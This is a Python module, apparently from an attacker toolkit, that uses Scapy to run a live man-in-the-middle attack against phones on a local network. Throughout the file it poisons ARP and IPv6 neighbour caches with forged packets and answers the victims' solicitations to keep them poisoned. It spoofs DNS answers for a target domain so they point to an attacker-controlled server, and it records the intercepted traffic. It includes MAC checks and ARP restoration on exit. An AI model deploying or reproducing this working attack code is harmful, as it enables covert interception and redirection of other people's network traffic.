"""Scapy engine for the supervised multi-target ARP/DNS worker.

Scapy is imported lazily so the controller, tests, and dry-run work without it.
Capture stores no packets, checks the stop event every 0.5 s (shutdown works in
traffic silence), re-resolves target MACs periodically, and restores every
target's gateway mapping on exit.
"""

from __future__ import annotations

import ipaddress
import threading
import time
from dataclasses import dataclass
from typing import Callable

from ..errors import WorkerError
from ..observe import PacketObservation


def _load():
    try:
        from scapy.all import (  # type: ignore
            ARP,
            DNS,
            DNSRR,
            IP,
            IPv6,
            ICMPv6ND_NA,
            ICMPv6ND_NS,
            ICMPv6NDOptDstLLAddr,
            TCP,
            UDP,
            AsyncSniffer,
            Ether,
            conf,
            get_if_hwaddr,
            send,
            sendp,
            srp,
        )
    except ImportError as exc:  # pragma: no cover - host dependency
        raise WorkerError(
            "scapy is not installed (python3 -m pip install -r attacker/requirements.txt)"
        ) from exc
    return {
        "ARP": ARP,
        "DNS": DNS,
        "DNSRR": DNSRR,
        "IP": IP,
        "IPv6": IPv6,
        "ICMPv6ND_NA": ICMPv6ND_NA,
        "ICMPv6ND_NS": ICMPv6ND_NS,
        "ICMPv6NDOptDstLLAddr": ICMPv6NDOptDstLLAddr,
        "TCP": TCP,
        "UDP": UDP,
        "AsyncSniffer": AsyncSniffer,
        "Ether": Ether,
        "conf": conf,
        "get_if_hwaddr": get_if_hwaddr,
        "send": send,
        "sendp": sendp,
        "srp": srp,
    }


def resolve_mac(
    iface: str, ip: str, timeout_s: float = 3.0, retry: int = 1
) -> str:
    scapy = _load()
    answer, _ = scapy["srp"](
        scapy["Ether"](dst="ff:ff:ff:ff:ff:ff") / scapy["ARP"](pdst=ip),
        timeout=timeout_s,
        retry=retry,
        iface=iface,
        verbose=False,
    )
    for _, received in answer:
        return str(received.hwsrc).lower()
    raise WorkerError(f"could not resolve MAC for {ip} on {iface}; is it online?")


def mac_to_link_local(mac: str) -> str:
    """Derive the EUI-64 link-local IPv6 address from a MAC address."""
    raw = bytes.fromhex(mac.replace(":", "").replace("-", ""))
    if len(raw) != 6:
        raise ValueError(f"invalid MAC: {mac!r}")
    first = raw[0] ^ 0x02
    eui = bytes([first]) + raw[1:3] + b"\xff\xfe" + raw[3:]
    return str(ipaddress.IPv6Address(int.from_bytes(b"\xfe\x80" + b"\x00" * 6 + eui, "big")))


def arp_restore(
    iface: str, target_ip: str, target_mac: str, gateway_ip: str, gateway_mac: str
) -> None:
    scapy = _load()
    packet = scapy["Ether"](dst=target_mac) / scapy["ARP"](
        op=2,
        psrc=gateway_ip,
        pdst=target_ip,
        hwdst=target_mac,
        hwsrc=gateway_mac,
    )
    scapy["sendp"](packet, iface=iface, count=5, inter=0.2, verbose=False)


def restore_arp_for_phone(iface: str, gateway_ip: str, phone_ip: str, phone_mac: str) -> str:
    gateway_mac = resolve_mac(iface, gateway_ip)
    arp_restore(iface, phone_ip, phone_mac, gateway_ip, gateway_mac)
    return gateway_mac


@dataclass(frozen=True)
class ArpDnsParams:
    iface: str
    targets: tuple[tuple[str, str], ...]
    gateway_ip: str
    domain: str
    vps_ip: str
    ipv6_address: str = ""
    attacker_ip: str = ""
    subnet: str = ""
    arp_interval_s: float = 0.25
    mac_recheck_interval_s: float = 30.0
    pending_recheck_interval_s: float = 5.0

    @property
    def target_ips(self) -> set[str]:
        return {ip for ip, _ in self.targets}


def select_dns_answer(
    qtype: int, ipv4: str, ipv6: str = ""
) -> tuple[str, str] | None:
    """Choose the spoofed answer for a DNS query type.

    * A (1)    -> IPv4 answer (always the Kali/attack IP);
    * AAAA (28)-> Kali routable IPv6 if present, else NODATA (empty NOERROR)
                  so dual-stack resolvers fall back to IPv4;
    * anything else -> None (do not spoof).
    """
    if qtype == 1:  # A
        return ("A", ipv4) if ipv4 else None
    if qtype == 28:  # AAAA
        return ("AAAA", ipv6) if ipv6 else ("NODATA", "")
    return None


def _metadata(
    scapy, packet, iface: str, attacker_mac: str, now: float
) -> PacketObservation | None:
    if not packet.haslayer(scapy["IP"]):
        return None
    ether = packet.getlayer(scapy["Ether"])
    ip = packet[scapy["IP"]]
    proto = "ip"
    sport = dport = 0
    if packet.haslayer(scapy["TCP"]):
        proto = "tcp"
        sport, dport = int(packet[scapy["TCP"]].sport), int(packet[scapy["TCP"]].dport)
    elif packet.haslayer(scapy["UDP"]):
        proto = "udp"
        sport, dport = int(packet[scapy["UDP"]].sport), int(packet[scapy["UDP"]].dport)
    src_mac = str(ether.src).lower() if ether is not None else ""
    dst_mac = str(ether.dst).lower() if ether is not None else ""
    # A forwarded copy leaves this host with our MAC as the Ethernet source but
    # still carries the target's IP source, so it is forwarding evidence.
    forwarded = bool(src_mac == attacker_mac and dst_mac != attacker_mac)
    return PacketObservation(
        ts=now,
        src_ip=str(ip.src),
        dst_ip=str(ip.dst),
        src_mac=src_mac,
        dst_mac=dst_mac,
        interface=iface,
        proto=proto,
        sport=sport,
        dport=dport,
        length=int(len(packet)),
        forwarded=forwarded,
    )


def run_arp_dns_attack(
    params: ArpDnsParams,
    stop_event: threading.Event,
    heartbeat: Callable[[], None],
    on_observation: Callable[[PacketObservation], None] | None = None,
    clock=None,
) -> None:
    """ARP-poison every target + answer DNS for them. Restores ARP on exit."""
    if not params.targets:
        raise WorkerError("no targets supplied to the ARP/DNS worker")
    scapy = _load()
    scapy["conf"].iface = params.iface
    scapy["conf"].verb = 0
    attacker_mac = str(scapy["get_if_hwaddr"](params.iface)).lower()
    gateway_mac = resolve_mac(params.iface, params.gateway_ip, timeout_s=1.0, retry=0)
    router_ll = ""
    if gateway_mac:
        try:
            router_ll = mac_to_link_local(gateway_mac)
        except ValueError:
            router_ll = ""

    target_macs: dict[str, str] = {}
    poisons: dict[str, list[object]] = {}
    ndp_poisons: dict[str, object] = {}
    # Targets that were offline/sleeping at startup (a phone in airplane mode,
    # for example) are kept pending and retried instead of being dropped for
    # the whole attack. Re-discovering it later must not require a restart.
    pending: dict[str, str] = {}
    ever_poisoned: set[str] = set()
    skipped: list[str] = []
    domain = params.domain.rstrip(".").lower()

    def activate(ip: str, mac: str) -> bool:
        mac = mac.lower()
        if ip in target_macs:
            return False
        target_macs[ip] = mac
        ever_poisoned.add(ip)
        # Send both an unsolicited reply and a forged request: some stacks
        # ignore unsolicited replies for an existing entry but still update the
        # sender mapping on an ARP request.
        broadcast = "ff:ff:ff:ff:ff:ff"
        arp_fields = dict(psrc=params.gateway_ip, hwsrc=attacker_mac)
        poisons[ip] = [
            # Unicast reply and request addressed to the target.
            scapy["Ether"](src=attacker_mac, dst=mac)
            / scapy["ARP"](op=2, pdst=ip, hwdst=mac, **arp_fields),
            scapy["Ether"](src=attacker_mac, dst=mac)
            / scapy["ARP"](op=1, pdst=ip, hwdst=mac, **arp_fields),
            # Broadcast ARP request "who has <target>? tell <gateway>" from the
            # attacker. Some Android/Linux stacks ignore unsolicited unicast
            # replies for an existing entry, but must process a broadcast ARP
            # request and learn the sender (gateway) mapping.
            scapy["Ether"](src=attacker_mac, dst=broadcast)
            / scapy["ARP"](
                op=1, pdst=ip, hwdst="00:00:00:00:00:00", **arp_fields
            ),
            # Broadcast gratuitous ARP announcement claiming the gateway IP.
            scapy["Ether"](src=attacker_mac, dst=broadcast)
            / scapy["ARP"](
                op=2,
                pdst=params.gateway_ip,
                hwdst=broadcast,
                **arp_fields,
            ),
            scapy["Ether"](src=attacker_mac, dst=broadcast)
            / scapy["ARP"](
                op=1,
                pdst=params.gateway_ip,
                hwdst="00:00:00:00:00:00",
                **arp_fields,
            ),
        ]
        # Advertise Kali's own attack IP (DNS-spoof answer / API host) to the
        # target so the phone's ARP entry for it is populated/refreshed without
        # waiting for a failed neighbor cache entry to expire.
        if params.vps_ip:
            poisons[ip].extend(
                [
                    scapy["Ether"](src=attacker_mac, dst=mac)
                    / scapy["ARP"](
                        op=1,
                        psrc=params.vps_ip,
                        pdst=ip,
                        hwdst=mac,
                        hwsrc=attacker_mac,
                    ),
                    scapy["Ether"](src=attacker_mac, dst=broadcast)
                    / scapy["ARP"](
                        op=1,
                        psrc=params.vps_ip,
                        pdst=ip,
                        hwdst="00:00:00:00:00:00",
                        hwsrc=attacker_mac,
                    ),
                ]
            )
        # IPv6 NDP poison for the phone's default router link-local address:
        # makes the phone send IPv6 DNS queries to Kali's MAC instead of the
        # router's MAC, so the IPv6 DNS spoofer below can answer them.
        if router_ll:
            try:
                target_ll = mac_to_link_local(mac)
                ndp_poisons[ip] = (
                    scapy["Ether"](src=attacker_mac, dst=mac)
                    / scapy["IPv6"](src=router_ll, dst=target_ll, hlim=255)
                    / scapy["ICMPv6ND_NA"](tgt=router_ll, R=0, S=0, O=1)
                    / scapy["ICMPv6NDOptDstLLAddr"](lladdr=attacker_mac)
                )
            except ValueError:
                ndp_poisons.pop(ip, None)
        return True

    for target_ip, target_mac in params.targets:
        expected_mac = target_mac.lower()
        try:
            observed = resolve_mac(params.iface, target_ip, timeout_s=0.8, retry=0)
        except WorkerError as exc:
            pending[target_ip] = expected_mac
            skipped.append(f"{target_ip}: {exc}")
            continue
        if observed != expected_mac:
            pending[target_ip] = expected_mac
            skipped.append(
                f"{target_ip}: MAC changed expected {expected_mac} observed {observed}"
            )
            continue
        activate(target_ip, expected_mac)
    if not target_macs:
        print(
            "[arp_dns] no targets reachable yet; will keep retrying: "
            + "; ".join(skipped or ["none"]),
            flush=True,
        )
    elif skipped:
        print(
            f"[arp_dns] skipped unreachable/changed target(s) (will retry): "
            f"{'; '.join(skipped)}",
            flush=True,
        )
    all_target_ips = sorted({ip for ip, _ in params.targets})

    ipv6_dns_spoofed = 0

    def handle_ipv6(packet) -> None:
        nonlocal ipv6_dns_spoofed
        ether = packet.getlayer(scapy["Ether"])
        if ether is None:
            return
        src_mac = str(ether.src).lower()
        if src_mac not in target_macs.values():
            return
        # Answer phone Neighbor Solicitations for the router link-local with
        # our MAC, so IPv6 NDP stays poisoned even after router replies.
        if router_ll and packet.haslayer(scapy["ICMPv6ND_NS"]):
            ns = packet[scapy["ICMPv6ND_NS"]]
            if str(ns.tgt).lower() == router_ll.lower():
                na = (
                    scapy["Ether"](src=attacker_mac, dst=src_mac)
                    / scapy["IPv6"](
                        src=router_ll,
                        dst=packet[scapy["IPv6"]].src,
                        hlim=255,
                    )
                    / scapy["ICMPv6ND_NA"](tgt=router_ll, R=0, S=1, O=1)
                    / scapy["ICMPv6NDOptDstLLAddr"](lladdr=attacker_mac)
                )
                try:
                    scapy["sendp"](na, iface=params.iface, verbose=False)
                except Exception:  # noqa: BLE001
                    pass
            return
        if not (
            packet.haslayer(scapy["UDP"])
            and packet.haslayer(scapy["DNS"])
        ):
            return
        udp = packet[scapy["UDP"]]
        if int(udp.dport) != 53:
            return
        dns = packet[scapy["DNS"]]
        if dns.qr != 0 or dns.qd is None:
            return
        qname = dns.qd.qname.decode("utf-8", "replace").rstrip(".").lower()
        if qname != domain:
            return  # non-target IPv6 DNS: leave unanswered; phone falls back to IPv4 DNS
        qtype = int(getattr(dns.qd, "qtype", 1) or 1)
        # Force AAAA NODATA so the phone uses the IPv4 attacker address.
        answer = select_dns_answer(qtype, params.vps_ip, "")
        if answer is None:
            return
        kind, value = answer
        if kind == "NODATA":
            dns_layer = scapy["DNS"](
                id=dns.id, qr=1, aa=1, rcode=0, qd=dns.qd
            )
        else:
            dns_layer = scapy["DNS"](
                id=dns.id,
                qr=1,
                aa=1,
                qd=dns.qd,
                an=scapy["DNSRR"](
                    rrname=dns.qd.qname,
                    type=kind,
                    ttl=60,
                    rdata=value,
                ),
            )
        reply = (
            scapy["Ether"](src=attacker_mac, dst=src_mac)
            / scapy["IPv6"](
                src=packet[scapy["IPv6"]].dst,
                dst=packet[scapy["IPv6"]].src,
            )
            / scapy["UDP"](sport=53, dport=udp.sport)
            / dns_layer
        )
        try:
            scapy["sendp"](reply, iface=params.iface, verbose=False)
            ipv6_dns_spoofed += 1
            if ipv6_dns_spoofed <= 5 or ipv6_dns_spoofed % 20 == 0:
                print(
                    f"[arp_dns] IPv6 DNS reply {ipv6_dns_spoofed} "
                    f"for {qname} -> {params.vps_ip}",
                    flush=True,
                )
        except Exception:  # noqa: BLE001
            pass

    def handle(packet) -> None:
        if stop_event.is_set():
            return
        # Answer the target's own ARP requests for the gateway with our MAC.
        # Some modern stacks ignore unsolicited replies but always honor a
        # reply to their solicited who-has request.
        if packet.haslayer(scapy["ARP"]) and packet.haslayer(scapy["Ether"]):
            arp = packet[scapy["ARP"]]
            arp_src_ip = str(arp.psrc)
            arp_src_mac = str(arp.hwsrc).lower()
            if pending.get(arp_src_ip) == arp_src_mac:
                # The pending device is awake and using its IP (e.g. it just
                # rejoined Wi-Fi). Validate its MAC before poisoning it.
                pending.pop(arp_src_ip, None)
                if activate(arp_src_ip, arp_src_mac):
                    print(
                        f"[arp_dns] target now reachable: {arp_src_ip} "
                        f"({arp_src_mac}); poisoning",
                        flush=True,
                    )
            if int(arp.op) == 1 and str(arp.pdst) == params.gateway_ip:
                requester_ip = arp_src_ip
                requester_mac = str(packet[scapy["Ether"]].src).lower()
                if requester_ip in target_macs:
                    forged = (
                        scapy["Ether"](src=attacker_mac, dst=requester_mac)
                        / scapy["ARP"](
                            op=2,
                            psrc=params.gateway_ip,
                            hwsrc=attacker_mac,
                            pdst=requester_ip,
                            hwdst=requester_mac,
                        )
                    )
                    scapy["sendp"](forged, iface=params.iface, verbose=False)
            return
        if packet.haslayer(scapy["IPv6"]):
            handle_ipv6(packet)
            return
        if packet.haslayer(scapy["IP"]):
            src_ip = str(packet[scapy["IP"]].src)
            dst_ip = str(packet[scapy["IP"]].dst)
            if src_ip not in target_macs and dst_ip not in target_macs:
                return
        observation = _metadata(
            scapy,
            packet,
            params.iface,
            attacker_mac,
            clock.now() if clock is not None else time.time(),
        )
        if observation is not None and on_observation is not None:
            on_observation(observation)
        if not (
            packet.haslayer(scapy["DNS"])
            and packet.haslayer(scapy["IP"])
            and packet.haslayer(scapy["UDP"])
        ):
            return
        ether = packet.getlayer(scapy["Ether"])
        if ether is None or str(ether.dst).lower() != attacker_mac:
            return  # only answer packets addressed to us, never forwarded copies
        if packet[scapy["IP"]].src not in target_macs:
            return
        dns = packet[scapy["DNS"]]
        if dns.qr != 0 or dns.qd is None:
            return
        qname = dns.qd.qname.decode("utf-8", "replace").rstrip(".").lower()
        if qname != domain:
            # The kernel FORWARD rule drops target DNS queries on port 53, so
            # forward non-target DNS queries ourselves toward the real gateway.
            if gateway_mac:
                forwarded_query = (
                    scapy["Ether"](src=attacker_mac, dst=gateway_mac)
                    / packet[scapy["IP"]]
                )
                scapy["sendp"](forwarded_query, iface=params.iface, verbose=False)
            return
        qtype = int(getattr(dns.qd, "qtype", 1) or 1)
        answer = select_dns_answer(qtype, params.vps_ip, params.ipv6_address)
        if answer is None:
            return
        kind, value = answer
        if kind == "NODATA":
            dns_layer = scapy["DNS"](id=dns.id, qr=1, aa=1, rcode=0, qd=dns.qd)
        else:
            dns_layer = scapy["DNS"](
                id=dns.id,
                qr=1,
                aa=1,
                qd=dns.qd,
                an=scapy["DNSRR"](
                    rrname=dns.qd.qname,
                    type=kind,
                    ttl=60,
                    rdata=value,
                ),
            )
        reply_mac = target_macs.get(str(packet[scapy["IP"]].src))
        if not reply_mac:
            return
        spoof = (
            scapy["Ether"](src=attacker_mac, dst=reply_mac)
            / scapy["IP"](src=packet[scapy["IP"]].dst, dst=packet[scapy["IP"]].src)
            / scapy["UDP"](
                sport=packet[scapy["UDP"]].dport, dport=packet[scapy["UDP"]].sport
            )
            / dns_layer
        )
        scapy["sendp"](spoof, iface=params.iface, verbose=False)

    filter_parts = [f"host {ip}" for ip in all_target_ips]
    if params.attacker_ip:
        if params.subnet:
            net = ipaddress.IPv4Network(params.subnet, strict=False)
            # Post-MASQUERADE forwarded packets have Kali's source IP, so
            # `host <target>` alone misses them. Capture outbound traffic from
            # Kali to off-subnet destinations too.
            filter_parts.append(
                f"(src host {params.attacker_ip} and "
                f"not dst net {net.network_address} mask {net.netmask})"
            )
        else:
            filter_parts.append(f"src host {params.attacker_ip}")
    filter_parts.extend(["udp port 53", "arp", "ip6"])
    sniffer = scapy["AsyncSniffer"](
        iface=params.iface,
        filter=" or ".join(filter_parts),
        prn=handle,
        store=False,
    )
    sniffer.start()
    last_send = 0.0
    last_mac_check = time.monotonic()
    last_pending_check = 0.0
    try:
        while not stop_event.is_set():
            now = time.monotonic()
            if now - last_send >= params.arp_interval_s:
                for packets in list(poisons.values()):
                    for poison in packets:
                        scapy["sendp"](poison, iface=params.iface, verbose=False)
                for ndp_poison in list(ndp_poisons.values()):
                    scapy["sendp"](ndp_poison, iface=params.iface, verbose=False)
                last_send = now
                heartbeat()
            if pending and now - last_pending_check >= params.pending_recheck_interval_s:
                for target_ip, expected_mac in list(pending.items()):
                    if stop_event.is_set():
                        break
                    try:
                        observed = resolve_mac(
                            params.iface, target_ip, timeout_s=0.4, retry=0
                        )
                    except WorkerError:
                        continue
                    if observed != expected_mac:
                        print(
                            f"[arp_dns] pending target {target_ip} MAC changed "
                            f"expected {expected_mac} observed {observed}; not poisoning",
                            flush=True,
                        )
                        continue
                    pending.pop(target_ip, None)
                    if activate(target_ip, expected_mac):
                        print(
                            f"[arp_dns] target now reachable: {target_ip} "
                            f"({expected_mac}); poisoning",
                            flush=True,
                        )
                last_pending_check = now
            if now - last_mac_check >= params.mac_recheck_interval_s:
                for target_ip, expected_mac in list(target_macs.items()):
                    if stop_event.is_set():
                        break
                    try:
                        observed = resolve_mac(
                            params.iface, target_ip, timeout_s=0.4, retry=0
                        )
                    except WorkerError as exc:
                        target_macs.pop(target_ip, None)
                        poisons.pop(target_ip, None)
                        ndp_poisons.pop(target_ip, None)
                        pending[target_ip] = expected_mac
                        print(
                            f"[arp_dns] target {target_ip} unreachable on recheck: {exc}; "
                            "will retry",
                            flush=True,
                        )
                        continue
                    if observed != expected_mac:
                        raise WorkerError(
                            f"target {target_ip} MAC changed to {observed}; stopping "
                            "before poisoning a different device"
                        )
                last_mac_check = now
            if stop_event.is_set():
                break
            stop_event.wait(0.5)
            heartbeat()
    finally:
        try:
            sniffer.stop()
        except Exception:  # noqa: BLE001 - cleanup best effort
            pass
        expected_by_ip = {ip: mac.lower() for ip, mac in params.targets}
        for target_ip in ever_poisoned:
            target_mac = expected_by_ip.get(target_ip, target_macs.get(target_ip, ""))
            if not target_mac:
                continue
            try:
                arp_restore(
                    params.iface,
                    target_ip,
                    target_mac,
                    params.gateway_ip,
                    gateway_mac,
                )
            except Exception:  # noqa: BLE001 - restore remaining targets
                continue
